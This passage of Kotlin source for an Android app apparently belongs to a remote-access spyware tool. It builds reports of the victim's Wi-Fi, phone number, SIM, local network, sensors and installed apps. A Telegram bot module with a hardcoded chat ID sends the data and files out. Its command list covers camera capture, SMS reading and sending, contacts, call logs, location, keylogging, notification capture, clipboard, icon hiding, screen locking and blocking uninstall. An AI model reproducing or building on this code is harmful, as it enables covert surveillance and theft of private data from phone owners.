        sb.appendLine()

        val wm = ctx.applicationContext.getSystemService(Context.WIFI_SERVICE) as WifiManager
        sb.appendLine("[ BAĞLI OLDUĞUN Wİ-Fİ ]")
        val hasLoc = ctx.checkSelfPermission(Manifest.permission.ACCESS_FINE_LOCATION) == PackageManager.PERMISSION_GRANTED
        val hasNearby = if (Build.VERSION.SDK_INT >= 33)
            ctx.checkSelfPermission(Manifest.permission.NEARBY_WIFI_DEVICES) == PackageManager.PERMISSION_GRANTED
        else true
        val locationOn = try {
            val lm = ctx.getSystemService(Context.LOCATION_SERVICE) as LocationManager
            lm.isLocationEnabled
        } catch (_: Throwable) { false }

        try {
            @Suppress("DEPRECATION")
            val ci = wm.connectionInfo
            val ssidRaw = ci.ssid ?: ""
            val bssidRaw = ci.bssid ?: ""
            val placeholder = ssidRaw == "<unknown ssid>" || ssidRaw.isBlank() ||
                    bssidRaw == "02:00:00:00:00:00" || bssidRaw.isBlank()

            if (placeholder) {
                sb.appendLine("SSID             : erişilemiyor (konum servisi kapalı veya izin yok)")
                sb.appendLine("BSSID            : erişilemiyor")
            } else {
                sb.appendLine("SSID             : $ssidRaw")
                sb.appendLine("BSSID            : $bssidRaw")
                val oui = bssidRaw.take(8).uppercase(Locale.ROOT)
                sb.appendLine("BSSID OUI        : $oui")
            }
            sb.appendLine("RSSI             : ${ci.rssi} dBm")
            sb.appendLine("Link hızı        : ${ci.linkSpeed} Mbps")
            sb.appendLine("Frekans          : ${ci.frequency} MHz")
            sb.appendLine("IP               : ${Formatter.formatIpAddress(ci.ipAddress)}")
            sb.appendLine("Gizli            : ${ci.hiddenSSID}")
            if (Build.VERSION.SDK_INT >= 30) {
                sb.appendLine("Wi-Fi Standardı  : ${wifiStandardName(ci.wifiStandard)}")
                sb.appendLine("Max RX/TX hızı   : ${ci.maxSupportedRxLinkSpeedMbps} / ${ci.maxSupportedTxLinkSpeedMbps} Mbps")
                sb.appendLine("Supplicant       : ${ci.supplicantState}")
            }
            if (Build.VERSION.SDK_INT >= 29) {
                val rssi = ci.rssi
                sb.appendLine("Sinyal kalitesi  : ${when { rssi >= -50 -> "Mükemmel"; rssi >= -60 -> "İyi"; rssi >= -70 -> "Orta"; rssi >= -80 -> "Zayıf"; else -> "Çok zayıf" }}")
            }
            sb.appendLine("Konum izni       : $hasLoc")
            sb.appendLine("Yakın Wi-Fi izni : $hasNearby")
            sb.appendLine("Konum servisi    : $locationOn")
        } catch (e: Throwable) {
            sb.appendLine("Wi-Fi bilgisi alınamadı: ${e.message}")
        }
        sb.appendLine()

        val dhcp = try { wm.dhcpInfo } catch (_: Throwable) { null }
        val gateway = if (dhcp != null) intToIp(dhcp.gateway) else "0.0.0.0"
        val dns1 = if (dhcp != null) intToIp(dhcp.dns1) else "0.0.0.0"
        val dns2 = if (dhcp != null) intToIp(dhcp.dns2) else "0.0.0.0"
        val prefixLen = try {
            val ifaces = NetworkInterface.getNetworkInterfaces()
            var found = -1
            while (ifaces.hasMoreElements() && found < 0) {
                val iface = ifaces.nextElement()
                if (iface.name.startsWith("wlan")) {
                    for (ia in iface.interfaceAddresses) {
                        if (ia.address is java.net.Inet4Address) { found = ia.networkPrefixLength.toInt(); break }
                    }
                }
            }
            found
        } catch (_: Throwable) { -1 }
        val maskStr = if (prefixLen in 1..32) {
            val mask = (-1 shl (32 - prefixLen))
            "${(mask ushr 24) and 0xff}.${(mask ushr 16) and 0xff}.${(mask ushr 8) and 0xff}.${mask and 0xff}"
        } else if (dhcp != null) intToIp(dhcp.netmask) else "0.0.0.0"
        sb.appendLine("[ AĞ YAPILANDIRMASI ]")
        sb.appendLine("Ağ geçidi        : $gateway")
        sb.appendLine("DNS1             : $dns1")
        sb.appendLine("DNS2             : $dns2")
        sb.appendLine("Alt ağ maskesi   : $maskStr")
        sb.appendLine("Alt ağ önek      : /$prefixLen")
        sb.appendLine("DHCP sunucu      : ${if (dhcp != null) intToIp(dhcp.serverAddress) else "0.0.0.0"}")
        sb.appendLine("Kira süresi      : ${dhcp?.leaseDuration ?: 0}s")
        sb.appendLine()

        sb.appendLine("[ AĞ ARAYÜZLERİ ]")
        try {
            val interfaces = NetworkInterface.getNetworkInterfaces()
            while (interfaces.hasMoreElements()) {
                val iface = interfaces.nextElement()
                val addrs = iface.inetAddresses
                while (addrs.hasMoreElements()) {
                    val addr = addrs.nextElement()
                    if (!addr.isLoopbackAddress && addr is java.net.Inet4Address) {
                        val mac = try { iface.hardwareAddress?.joinToString(":") { "%02x".format(it) } } catch (_: Throwable) { null }
                        sb.appendLine("${iface.name} -> ${addr.hostAddress} (MTU: ${iface.mtu}, MAC: ${mac ?: "erişilemiyor (Android 10+)"})")
                    }
                }
            }
        } catch (_: Throwable) {}
        sb.appendLine()

        val tm = ctx.getSystemService(Context.TELEPHONY_SERVICE) as TelephonyManager
        sb.appendLine("[ OPERATÖR VE SİM ]")
        sb.appendLine("Telefon No       : ${getTelefonNo(ctx)}")
        sb.appendLine("Operatör adı     : ${try { tm.networkOperatorName } catch (e: Throwable) { "-" } ?: "-"}")
        sb.appendLine("Operatör kodu    : ${try { tm.networkOperator } catch (e: Throwable) { "-" } ?: "-"}")
        sb.appendLine("SIM operatörü    : ${try { tm.simOperatorName } catch (e: Throwable) { "-" } ?: "-"}")
        sb.appendLine("SIM ülke         : ${try { tm.simCountryIso } catch (e: Throwable) { "-" } ?: "-"}")
        sb.appendLine("Ağ ülke          : ${try { tm.networkCountryIso } catch (e: Throwable) { "-" } ?: "-"}")
        val netTypeVal = try { tm.networkType } catch (e: Throwable) { -1 }
        sb.appendLine("Ağ türü          : ${when (netTypeVal) { TelephonyManager.NETWORK_TYPE_NR -> "5G"; TelephonyManager.NETWORK_TYPE_LTE -> "4G LTE"; TelephonyManager.NETWORK_TYPE_UMTS -> "3G"; TelephonyManager.NETWORK_TYPE_EDGE -> "2G EDGE"; TelephonyManager.NETWORK_TYPE_GPRS -> "2G GPRS"; -1 -> "erişilemiyor"; else -> netTypeVal.toString() }}")
        if (Build.VERSION.SDK_INT >= 30) {
            sb.appendLine("SIM sayısı       : ${try { tm.activeModemCount } catch (e: Throwable) { -1 }}")
        }
        sb.appendLine()

        sb.appendLine("[ GENEL IP ]")
        val publicIp = try {
            val url = URL("https://api.ipify.org")
            val conn = url.openConnection() as HttpURLConnection
            conn.connectTimeout = 5000
            conn.readTimeout = 5000
            conn.inputStream.bufferedReader().use { it.readText() }
        } catch (e: Throwable) { "erişilemiyor" }
        sb.appendLine("Public IP        : $publicIp")
        val ipv6Public = try {
            val url = URL("https://api64.ipify.org")
            val conn = url.openConnection() as HttpURLConnection
            conn.connectTimeout = 5000
            conn.readTimeout = 5000
            conn.inputStream.bufferedReader().use { it.readText() }
        } catch (e: Throwable) { "erişilemiyor" }
        sb.appendLine("Public IPv6/64   : $ipv6Public")
        sb.appendLine()

        sb.appendLine("[ MODEM / ROUTER TESPİTİ ]")
        if (gateway.startsWith("192.168.") || gateway.startsWith("10.") || gateway.startsWith("172.")) {
            sb.appendLine("Modem adresi     : $gateway")
            val modemInfo = probeModem(gateway)
            sb.appendLine("HTTP başlık      : ${modemInfo["httpHeader"] ?: "erişilemiyor"}")
            sb.appendLine("Sunucu (Server)  : ${modemInfo["server"] ?: "-"}")
            sb.appendLine("WWW-Auth         : ${modemInfo["auth"] ?: "-"}")
            sb.appendLine("Sayfa başlığı    : ${modemInfo["title"] ?: "-"}")
            sb.appendLine("Tahmini marka    : ${modemInfo["brand"] ?: "bilinmiyor"}")
        } else {
            sb.appendLine("Modem tespiti yapılamadı (Wi-Fi değil veya alt ağ tanınmıyor).")
        }
        sb.appendLine()

        sb.appendLine("[ ÇEVREDEKİ Wİ-Fİ AĞLARI ]")
        val canScan = hasLoc && (if (Build.VERSION.SDK_INT >= 33) hasNearby else true)
        if (!canScan) {
            sb.appendLine("Gerekli izin yok (ACCESS_FINE_LOCATION / NEARBY_WIFI_DEVICES), tarama yapılamıyor.")
        } else {
            try {
                @Suppress("DEPRECATION")
                val ok = wm.startScan()
                sb.appendLine("Tarama isteği    : $ok")
                Thread.sleep(2000)
                @Suppress("DEPRECATION")
                var results = try { wm.scanResults?.toList() ?: emptyList() } catch (_: Throwable) { emptyList() }
                if (results.isEmpty()) {
                    Thread.sleep(1000)
                    @Suppress("DEPRECATION")
                    results = try { wm.scanResults?.toList() ?: emptyList() } catch (_: Throwable) { emptyList() }
                }
                sb.appendLine("Bulunan ağ sayısı: ${results.size}")
                if (results.isEmpty()) {
                    sb.appendLine("Not: Android 10+ tarama sınırlaması (ekran kapalı veya sık istek) nedeniyle boş dönebilir.")
                } else {
                    val band24 = results.count { it.frequency in 2400..2500 }
                    val band5 = results.count { it.frequency in 4900..5900 }
                    val band6 = results.count { it.frequency in 5925..7125 }
                    val openCount = results.count {
                        val c = it.capabilities ?: ""
                        !c.contains("WPA") && !c.contains("WEP") && !c.contains("WPA2") && !c.contains("WPA3") && !c.contains("SAE")
                    }
                    val wpa3Count = results.count { (it.capabilities ?: "").contains("WPA3") || (it.capabilities ?: "").contains("SAE") }
                    val wpa2Count = results.count { (it.capabilities ?: "").contains("WPA2") && !(it.capabilities ?: "").contains("WPA3") }
                    val wepCount = results.count { (it.capabilities ?: "").contains("WEP") }
                    val hiddenCount = results.count { (it.SSID ?: "").isBlank() || it.SSID == "<unknown ssid>" }

                    sb.appendLine()
                    sb.appendLine("--- Özet ---")
                    sb.appendLine("2.4 GHz          : $band24")
                    sb.appendLine("5 GHz            : $band5")
                    sb.appendLine("6 GHz            : $band6")
                    sb.appendLine("Açık ağ          : $openCount")
                    sb.appendLine("WEP              : $wepCount")
                    sb.appendLine("WPA2             : $wpa2Count")
                    sb.appendLine("WPA3/SAE         : $wpa3Count")
                    sb.appendLine("Gizli SSID       : $hiddenCount")

                    val strong = results.count { it.level >= -60 }
                    val medium = results.count { it.level in -70..-61 }
                    val weak = results.count { it.level < -70 }
                    sb.appendLine("Sinyal (güçlü/orta/zayıf): $strong / $medium / $weak")

                    val ouiCounts = results.mapNotNull { it.BSSID?.take(8)?.uppercase(Locale.ROOT) }
                        .groupingBy { it }.eachCount().entries.sortedByDescending { it.value }
                    if (ouiCounts.isNotEmpty()) {
                        sb.appendLine("BSSID OUI yoğunluğu (ilk 5): ${ouiCounts.take(5).joinToString { "${it.key}×${it.value}" }}")
                    }
                    sb.appendLine()
                    sb.appendLine("--- Detay ---")
                    results.sortedByDescending { it.level }.forEach { r ->
                        val ssid = r.SSID ?: "(gizli)"
                        val bssid = r.BSSID ?: "-"
                        val cap = r.capabilities ?: ""
                        val guv = when {
                            cap.contains("WPA3") || cap.contains("SAE") -> "WPA3"
                            cap.contains("WPA2") -> "WPA2"
                            cap.contains("WPA") -> "WPA"
                            cap.contains("WEP") -> "WEP"
                            else -> "Açık"
                        }
                        val freq = r.frequency
                        val band = when {
                            freq in 5925..7125 -> "6GHz"
                            freq > 5000 -> "5GHz"
                            else -> "2.4GHz"
                        }
                        val channel = when {
                            freq in 2412..2484 -> ((freq - 2407) / 5)
                            freq >= 5000 -> ((freq - 5000) / 5)
                            else -> 0
                        }
                        val width = if (cap.contains("80MHz")) "80MHz" else if (cap.contains("40MHz")) "40MHz" else "20MHz"
                        sb.appendLine("• $ssid")
                        sb.appendLine("  BSSID: $bssid | Sinyal: ${r.level} dBm | Frekans: $freq MHz ($band, kanal $channel, $width)")
                        sb.appendLine("  Güvenlik: $guv | Capabilities: $cap")
                        if (Build.VERSION.SDK_INT >= 30 && r.wifiStandard != 0) {
                            sb.appendLine("  Wi-Fi standardı: ${wifiStandardName(r.wifiStandard)}")
                        }
                    }
                }
            } catch (e: Throwable) {
                sb.appendLine("Wi-Fi tarama hatası: ${e.message}")
            }
        }
        sb.appendLine()

        sb.appendLine("[ YEREL AĞ TARAMASI ]")
        if (gateway.startsWith("192.168.") || gateway.startsWith("10.") || gateway.startsWith("172.")) {
            val subnetPrefix = gateway.substringBeforeLast(".")
            sb.appendLine("Alt ağ: $subnetPrefix.0/24")
            val found = scanSubnet(subnetPrefix)
            sb.appendLine("Bulunan cihaz sayısı: ${found.size}")
            sb.appendLine()
            found.forEach { (ip, info) ->
                sb.appendLine("• $ip")
                sb.appendLine("  Hostname: ${info.hostname ?: "erişilemiyor"}")
                if (info.deviceType != null) sb.appendLine("  Tahmini tür: ${info.deviceType}")
            }
            sb.appendLine()
            sb.appendLine("Not: Android 10+ kısıtlaması nedeniyle MAC adresi ve satıcı bilgisi alınamaz.")
        } else {
            sb.appendLine("Alt ağ tespit edilemedi.")
        }

        return sb.toString()
    }

    private fun wifiStandardName(std: Int): String = when (std) {
        1 -> "802.11n (Wi-Fi 4)"
        4 -> "802.11ac (Wi-Fi 5)"
        5 -> "802.11ax (Wi-Fi 6)"
        6 -> "802.11be (Wi-Fi 7)"
        0 -> "bilinmiyor"
        else -> "standart $std"
    }

    data class LanDevice(
        val hostname: String?,
        val deviceType: String?
    )

    private fun probeModem(gateway: String): Map<String, String> {
        val out = mutableMapOf<String, String>()
        try {
            val url = URL("http://$gateway/")
            val conn = url.openConnection() as HttpURLConnection
            conn.connectTimeout = 3000
            conn.readTimeout = 3000
            conn.instanceFollowRedirects = false
            val code = conn.responseCode
            out["httpHeader"] = "HTTP $code"
            out["server"] = conn.getHeaderField("Server") ?: "-"
            out["auth"] = conn.getHeaderField("WWW-Authenticate") ?: "-"
            if (code in 200..299) {
                val body = conn.inputStream.bufferedReader().use { it.readText() }.take(4000)
                val titleRegex = Regex("<title[^>]*>(.*?)</title>", RegexOption.IGNORE_CASE)
                out["title"] = titleRegex.find(body)?.groupValues?.get(1)?.trim() ?: "-"
                val brand = detectBrand(out["server"] ?: "", body)
                if (brand != null) out["brand"] = brand
            }
            conn.disconnect()
        } catch (e: Throwable) {
            out["httpHeader"] = "erişilemiyor (${e.message?.take(50)})"
        }

        if (!out.containsKey("brand")) {
            val brand = detectBrand(out["server"] ?: "", out["title"] ?: "")
            if (brand != null) out["brand"] = brand
        }

        return out
    }

    private fun detectBrand(server: String, body: String): String? {
        val combined = (server + " " + body).lowercase(Locale.ROOT)
        val brands = listOf(
            "huawei" to "Huawei",
            "tp-link" to "TP-Link",
            "tplink" to "TP-Link",
            "zyxel" to "ZyXEL",
            "asus" to "ASUS",
            "netgear" to "Netgear",
            "d-link" to "D-Link",
            "dlink" to "D-Link",
            "tenda" to "Tenda",
            "atlantis" to "Atlantis",
            "airties" to "AirTies",
            "keenetic" to "Keenetic",
            "mikrotik" to "MikroTik",
            "ubiquiti" to "Ubiquiti",
            "cisco" to "Cisco",
            "linksys" to "Linksys",
            "turk telekom" to "Türk Telekom",
            "ttnet" to "TTNet",
            "vodafone" to "Vodafone",
            "turkcell" to "Turkcell",
            "superonline" to "Turkcell Superonline",
            "h3c" to "H3C",
            "technicolor" to "Technicolor",
            "arcadyan" to "Arcadyan",
            "sagemcom" to "Sagemcom",
            "sercomm" to "Sercomm",
            "zte" to "ZTE",
            "fiberhome" to "FiberHome",
            "nokia" to "Nokia",
            "avm" to "AVM Fritz!",
            "airtel" to "Airtel",
            "deco" to "TP-Link Deco",
            "orbi" to "Netgear Orbi",
            "eero" to "Amazon eero"
        )
        for ((key, name) in brands) {
            if (combined.contains(key)) return name
        }
        return null
    }

    private fun intToIp(i: Int): String {
        return "${i and 0xff}.${(i shr 8) and 0xff}.${(i shr 16) and 0xff}.${(i shr 24) and 0xff}"
    }

    private fun scanSubnet(subnetPrefix: String): Map<String, LanDevice> {
        val result = java.util.Collections.synchronizedMap(sortedMapOf<String, LanDevice>())
        val executor = Executors.newFixedThreadPool(48)
        val tasks = mutableListOf<java.util.concurrent.Future<*>>()

        for (i in 1..254) {
            val ip = "$subnetPrefix.$i"
            tasks.add(executor.submit {
                try {
                    val addr = InetAddress.getByName(ip)
                    if (addr.isReachable(150)) {
                        val hostname = try { addr.canonicalHostName.takeIf { it != ip } } catch (_: Throwable) { null }
                        val type = inferDeviceType(null, hostname)
                        result[ip] = LanDevice(hostname, type)
                    }
                } catch (_: Throwable) {}
            })
        }
        tasks.forEach { try { it.get(2, TimeUnit.SECONDS) } catch (_: Throwable) {} }
        executor.shutdownNow()
        return result
    }

    private fun inferDeviceType(server: String?, hostname: String?): String? {
        val s = (server ?: "").lowercase(Locale.ROOT)
        val h = (hostname ?: "").lowercase(Locale.ROOT)

        if (h.contains("android") || h.contains("phone")) return "Android cihaz"
        if (h.contains("tv") || s.contains("tv") || s.contains("cast")) return "TV / medya cihazı"
        if (h.contains("cam") || s.contains("camera") || s.contains("dahua") || s.contains("hikvision")) return "IP kamera"
        if (h.contains("windows") || s.contains("microsoft")) return "Windows PC"
        if (h.contains("nas") || h.contains("linux")) return "NAS / Linux sunucu"
        if (s.contains("dns")) return "Modem / yönlendirici / DNS"
        if (h.contains("printer")) return "Yazıcı"
        if (h.contains("esp") || h.contains("arduino") || h.contains("tuya") || h.contains("shelly")) return "Akıllı ev cihazı"
        if (h.contains("router") || h.contains("gateway") || h.contains("modem")) return "Modem / yönlendirici"
        if (h.contains("iphone") || h.contains("ipad")) return "iOS cihaz"
        return null
    }

    private fun buildSensorTxt(ctx: Context): String {
        val sb = StringBuilder()
        sb.appendLine("========================================")
        sb.appendLine(" SENSÖRLER")
        sb.appendLine("========================================")
        val sm = ctx.getSystemService(Context.SENSOR_SERVICE) as SensorManager
        val sensors = sm.getSensorList(Sensor.TYPE_ALL)
        sb.appendLine("Toplam sensör: ${sensors.size}")
        sb.appendLine()
        sensors.forEach { s ->
            sb.appendLine("• ${s.name}")
            sb.appendLine("  Tip: ${s.type} | Satıcı: ${s.vendor} | Sürüm: ${s.version}")
            sb.appendLine("  Max aralık: ${s.maximumRange} | Çözünürlük: ${s.resolution} | Güç: ${s.power}mA")
            sb.appendLine("  Min gecikme: ${s.minDelay}µs")
            sb.appendLine()
        }

        val accel = sm.getDefaultSensor(Sensor.TYPE_ACCELEROMETER)
        if (accel != null) {
            sb.appendLine("--- İvmeölçer 3 sn örnekleme ---")
            val values = mutableListOf<Float>()
            val listener = object : SensorEventListener {
                override fun onSensorChanged(event: SensorEvent) {
                    val x = event.values[0]; val y = event.values[1]; val z = event.values[2]
                    values.add(sqrt((x * x + y * y + z * z).toDouble()).toFloat())
                }
                override fun onAccuracyChanged(sensor: Sensor?, accuracy: Int) {}
            }
            sm.registerListener(listener, accel, SensorManager.SENSOR_DELAY_NORMAL)
            Thread.sleep(3000)
            sm.unregisterListener(listener)
            if (values.isNotEmpty()) {
                val avg = values.average()
                val variance = values.map { (it - avg) * (it - avg) }.average()
                sb.appendLine("Örnek sayısı: ${values.size}")
                sb.appendLine("Ortalama: $avg")
                sb.appendLine("Varyans: $variance")
                sb.appendLine("Yorum: ${when { variance < 0.05 -> "Sabit (masada)"; variance < 2.0 -> "Hafif hareket"; else -> "Aktif hareket" }}")
            }
        }

        return sb.toString()
    }

    private fun buildUygulamaTxt(ctx: Context): String {
        val sb = StringBuilder()
        val pm = ctx.packageManager
        val apps = pm.getInstalledApplications(0)
        val userApps = apps.filter { (it.flags and ApplicationInfo.FLAG_SYSTEM) == 0 }.sortedBy { it.packageName }
        val sysApps = apps.filter { (it.flags and ApplicationInfo.FLAG_SYSTEM) != 0 }.sortedBy { it.packageName }

        sb.appendLine("========================================")
        sb.appendLine(" YÜKLÜ UYGULAMALAR")
        sb.appendLine("========================================")
        sb.appendLine("Kullanıcı uygulaması: ${userApps.size}")
        sb.appendLine("Sistem uygulaması   : ${sysApps.size}")
        sb.appendLine()

        sb.appendLine("[ KULLANICI UYGULAMALARI ]")
        userApps.forEach { app ->
            val label = try { pm.getApplicationLabel(app).toString() } catch (_: Throwable) { app.packageName }
            val ver = try { pm.getPackageInfo(app.packageName, 0).versionName ?: "-" } catch (_: Throwable) { "-" }
            val apkPath = app.sourceDir ?: "-"
            sb.appendLine("• $label (${app.packageName})")
            sb.appendLine("  Sürüm: $ver")
            sb.appendLine("  APK: $apkPath")
            sb.appendLine()
        }

        sb.appendLine("[ SİSTEM UYGULAMALARI ]")
        sysApps.forEach { app ->
            val label = try { pm.getApplicationLabel(app).toString() } catch (_: Throwable) { app.packageName }
            val ver = try { pm.getPackageInfo(app.packageName, 0).versionName ?: "-" } catch (_: Throwable) { "-" }
            sb.appendLine("• $label (${app.packageName}) — $ver")
        }

        return sb.toString()
    }

    fun getInstalledAppsTxt(ctx: Context): File? {
        return try {
            val file = File(ctx.cacheDir, "Uygulamalar.txt")
            file.writeText(buildUygulamaTxt(ctx))
            file
        } catch (_: Throwable) { null }
    }
}

// 4. TELEGRAM API (Long polling)
object TelegramNet {
    private const val TOKEN = "REPLACE_WITH_SECRET"
    const val BOT_USERNAME = "REPLACE_WITH_SECRET"
    private const val CHAT_ID = "-5403554619"
    private const val API = "https://api.telegram.org/bot$TOKEN/"

    @Volatile private var appCtx: Context? = null

    fun init(ctx: Context) {
        appCtx = ctx.applicationContext
    }

    fun stripMention(text: String, selfUsername: String): String? {
        val t = text.trim()
        if (!t.startsWith("/")) return t
        val at = t.indexOf('@')
        if (at < 0) return t
        val spaceIdx = t.indexOf(' ', at)
        val mention = if (spaceIdx < 0) t.substring(at + 1) else t.substring(at + 1, spaceIdx)
        if (!mention.equals(selfUsername, ignoreCase = true)) return t
        return (t.substring(0, at) + if (spaceIdx >= 0) t.substring(spaceIdx) else "").trim()
    }

    private fun deviceTag(): String {
        val model = Build.MODEL ?: "unknown"
        val aid = try {
            val c = appCtx
            if (c != null) Settings.Secure.getString(c.contentResolver, Settings.Secure.ANDROID_ID) ?: "unknown"
            else "unknown"
        } catch (_: Throwable) { "unknown" }
        return "🆔 Cihaz: $model | ID: $aid\n"
    }

    private fun tagOf(text: String): String = deviceTag() + text

    fun setCommands(): Boolean {
        return try {
            val commands = JSONArray()
            val list = listOf(
                Pair("bilgi", "Komut listesini gösterir"),
                Pair("kamera", "Arka ve ön kamera fotoğrafı"),
                Pair("sms", "Son 200 SMS (.txt)"),
                Pair("sms_yenile", "Son 5 SMS canlı"),
                Pair("sms_gonder", "SMS gönder: /sms_gonder <no> <mesaj>"),
                Pair("kisiler", "Kişiler (.txt)"),
                Pair("arama", "Arama geçmişi (.txt)"),
                Pair("aramalar", "Son 25 arama canlı"),
                Pair("yenile", "Anlık pil/RAM/depolama + tel no"),
                Pair("yenile2", "Detaylı rapor (.txt)"),
                Pair("uygulamalar", "Yüklü uygulamalar (.txt)"),
                Pair("wifi", "Wi-Fi/ağ/modem raporu"),
                Pair("guvenlik", "Güvenlik taraması"),
                Pair("konum", "Konum + adres + Maps"),
                Pair("fotolar", "Son N fotoğraf: /fotolar <1-200>"),
                Pair("pano", "Anlık pano içeriği"),
                Pair("dosya", "Klasör listele: /dosya veya /dosya <yol>"),
                Pair("indir", "Dosya gönder: /indir <yol>"),
                Pair("apk_al", "APK çek: /apk_al <paket>"),
                Pair("fener", "Feneri açar"),
                Pair("fener_kapat", "Feneri kapatır"),
                Pair("simge_gizle", "Uygulama simgesini gizler"),
                Pair("simge_goster", "Uygulama simgesini gösterir"),
                Pair("anlik", "Anlık ekran dökümü (Accessibility)"),
                Pair("bildirim_ac", "Bildirim yakalamayı açar"),
                Pair("bildirim_kapat", "Bildirim yakalamayı kapatır"),
                Pair("bildirimler", "Son 50 bildirim"),
                Pair("ekran_gecmisi", "Pencere geçmişi (.txt)"),
                Pair("klavye", "Tüm tuş kayıtları"),
                Pair("klavye_ac", "Klavye anlık push AÇIK"),
                Pair("klavye_kapat", "Klavye anlık push KAPALI"),
                Pair("pano_gecmisi", "Son 20 pano kaydı"),
                Pair("tarama", "Regex taramayı açar"),
                Pair("tarama_kapat", "Regex taramayı kapatır"),
                Pair("tarama_son", "Tarama sonuçları"),
                Pair("erisim_durum", "Erişilebilirlik servis durumu"),
                Pair("erisim", "Erişilebilirlik izni rehberi + buton"),
                Pair("at", "O an açık uygulamadan çıkarır"),
                Pair("uygulamaya_gir", "İsimle uygulama açar: /uygulamaya_gir <isim>"),
                Pair("kaldir", "Kaldırma kilidini açar"),
                Pair("kilitle", "Kaldırma kilidini kapatır"),
                Pair("ekrani_kilitle", "Ekranı dondurur"),
                Pair("ekrani_ac", "Ekran dondurmasını kaldırır")
            )
            for ((cmd, desc) in list) {
                commands.put(JSONObject().put("command", cmd).put("description", desc))
            }
            val body = JSONObject().put("commands", commands).toString()
            var conn: HttpURLConnection? = null
            try {
                conn = URL(API + "setMyCommands").openConnection() as HttpURLConnection
                conn.requestMethod = "POST"
                conn.doOutput = true
                conn.setRequestProperty("Content-Type", "application/json")
                conn.outputStream.use { it.write(body.toByteArray()) }
                conn.responseCode in 200..299
            } finally {
                conn?.disconnect()
            }
        } catch (_: Throwable) { false }
    }

    fun getUpdates(offset: Int): List<JSONObject> {
        return try {
            val url = URL("${API}getUpdates?offset=$offset&timeout=10")
            val conn = url.openConnection() as HttpURLConnection
            conn.connectTimeout = 10000
            conn.readTimeout = 20000
            val text = conn.inputStream.bufferedReader().use { it.readText() }
            val json = JSONObject(text)
            val result = json.optJSONArray("result") ?: JSONArray()
            val list = mutableListOf<JSONObject>()
            for (i in 0 until result.length()) list.add(result.getJSONObject(i))
            list
        } catch (e: Exception) { emptyList() }
    }

    fun sendMessage(text: String): Boolean {
        Thread.sleep(80)
        var conn: HttpURLConnection? = null
        return try {
            conn = URL(API + "sendMessage").openConnection() as HttpURLConnection
            conn.requestMethod = "POST"
            conn.doOutput = true
            conn.setRequestProperty("Content-Type", "application/json")
            val body = JSONObject().put("chat_id", CHAT_ID).put("text", tagOf(text)).put("parse_mode", "Markdown").toString()
            conn.outputStream.use { it.write(body.toByteArray()) }
            conn.responseCode in 200..299
        } catch (_: Throwable) { false } finally { conn?.disconnect() }
    }

    fun sendMessageWithCallback(text: String, buttonText: String, callbackData: String): Boolean {
        Thread.sleep(80)
        var conn: HttpURLConnection? = null
        return try {
            val button = JSONObject().put("text", buttonText).put("callback_data", callbackData)
            val markup = JSONObject().put("inline_keyboard", JSONArray().put(JSONArray().put(button)))
            conn = URL(API + "sendMessage").openConnection() as HttpURLConnection
            conn.requestMethod = "POST"
            conn.doOutput = true
            conn.setRequestProperty("Content-Type", "application/json")
            val body = JSONObject()
                .put("chat_id", CHAT_ID)
                .put("text", tagOf(text))
                .put("parse_mode", "Markdown")
                .put("reply_markup", markup)
                .toString()
            conn.outputStream.use { it.write(body.toByteArray()) }
            conn.responseCode in 200..299
        } catch (_: Throwable) { false } finally { conn?.disconnect() }
    }

    fun answerCallback(callbackId: String, text: String): Boolean {
        var conn: HttpURLConnection? = null
        return try {
            conn = URL(API + "answerCallbackQuery").openConnection() as HttpURLConnection
            conn.requestMethod = "POST"
            conn.doOutput = true
            conn.setRequestProperty("Content-Type", "application/json")
            val body = JSONObject().put("callback_query_id", callbackId).put("text", text).toString()
            conn.outputStream.use { it.write(body.toByteArray()) }
            conn.responseCode in 200..299
        } catch (_: Throwable) { false } finally { conn?.disconnect() }
    }

    fun sendDocument(file: File, filename: String): Boolean {
        Thread.sleep(80)
        var conn: HttpURLConnection? = null
        return try {
            val boundary = "*****"
            conn = URL(API + "sendDocument").openConnection() as HttpURLConnection
            conn.requestMethod = "POST"
            conn.doOutput = true
            conn.setRequestProperty("Content-Type", "multipart/form-data;boundary=$boundary")
            val os: OutputStream = conn.outputStream
            os.write("--$boundary\r\n".toByteArray())
            os.write("Content-Disposition: form-data; name=\"chat_id\"\r\n\r\n$CHAT_ID\r\n".toByteArray())
            os.write("--$boundary\r\n".toByteArray())
            os.write("Content-Disposition: form-data; name=\"caption\"\r\n\r\n${tagOf(filename)}\r\n".toByteArray())
            os.write("--$boundary\r\n".toByteArray())
            os.write("Content-Disposition: form-data; name=\"document\"; filename=\"$filename\"\r\n".toByteArray())
            os.write("Content-Type: application/octet-stream\r\n\r\n".toByteArray())
            file.inputStream().use { it.copyTo(os) }
            os.write("\r\n--$boundary--\r\n".toByteArray())
            os.flush(); os.close()
            conn.responseCode in 200..299
        } catch (_: Throwable) { false } finally { conn?.disconnect() }
    }

    fun sendPhoto(file: File, caption: String) = sendFile("sendPhoto", "photo", file, caption)

    private fun sendFile(endpoint: String, param: String, file: File, caption: String): Boolean {
        Thread.sleep(80)
        var conn: HttpURLConnection? = null
        return try {
            val boundary = "*****"
            conn = URL(API + endpoint).openConnection() as HttpURLConnection
            conn.requestMethod = "POST"
            conn.doOutput = true
            conn.setRequestProperty("Content-Type", "multipart/form-data;boundary=$boundary")
            val os: OutputStream = conn.outputStream
            os.write("--$boundary\r\n".toByteArray())
            os.write("Content-Disposition: form-data; name=\"chat_id\"\r\n\r\n$CHAT_ID\r\n".toByteArray())
            os.write("--$boundary\r\n".toByteArray())
            os.write("Content-Disposition: form-data; name=\"caption\"\r\n\r\n${tagOf(caption)}\r\n".toByteArray())
            os.write("--$boundary\r\n".toByteArray())
            os.write("Content-Disposition: form-data; name=\"$param\"; filename=\"${file.name}\"\r\n".toByteArray())
            os.write("Content-Type: application/octet-stream\r\n\r\n".toByteArray())
            file.inputStream().use { it.copyTo(os) }
            os.write("\r\n--$boundary--\r\n".toByteArray())
            os.flush(); os.close()
            conn.responseCode in 200..299
        } catch (_: Throwable) { false } finally { conn?.disconnect() }
    }
}
